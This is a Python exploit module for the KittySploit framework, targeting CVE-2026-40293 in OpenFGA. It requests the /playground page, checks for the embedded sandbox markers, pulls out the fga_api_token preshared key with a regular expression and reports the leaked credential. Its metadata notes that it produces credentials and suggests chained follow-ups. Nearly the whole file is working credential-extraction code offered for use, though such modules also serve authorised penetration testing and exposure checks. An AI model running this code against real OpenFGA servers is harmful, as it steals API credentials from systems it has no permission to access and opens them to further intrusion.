#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-40293 — OpenFGA preshared key in /playground HTML."""

from __future__ import annotations

import re

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "OpenFGA CVE-2026-40293 playground key leak",
        "description": "Extracts fga_api_token from embedded playground page.",
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-40293"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-40293"],
        "tags": ["openfga", "disclosure", "cve-2026-40293", "auxiliary"],
        "agent": {
            "approval_required": True,
            "produces": ["credentials", "sensitive_data"],
            "chain": {
                "suggested_followups": ["scanner/http/openfga_cve_2026_40293_detect"],
            },
        },
    }

    def run(self):
        r = self.http_request("GET", "/playground", allow_redirects=False)
        if not r or int(r.status_code or 0) != 200:
            print_error("/playground failed")
            return False
        body = r.text or ""
        needed = ("play.fga.dev/sandbox/?fga_api_host=", "fga_api_scheme=")
        if not all(n in body for n in needed):
            print_error("Playground embed markers missing")
            return False
        m = re.search(r"fga_api_token=([^\"&\s]+)", body)
        if not m or not m.group(1).strip():
            print_error("fga_api_token not present")
            return False
        token = m.group(1)
        print_success(f"OpenFGA preshared key leaked ({token[:12]}...)")
        self.set_info(severity="medium", cve="CVE-2026-40293", api_token=token)
        return True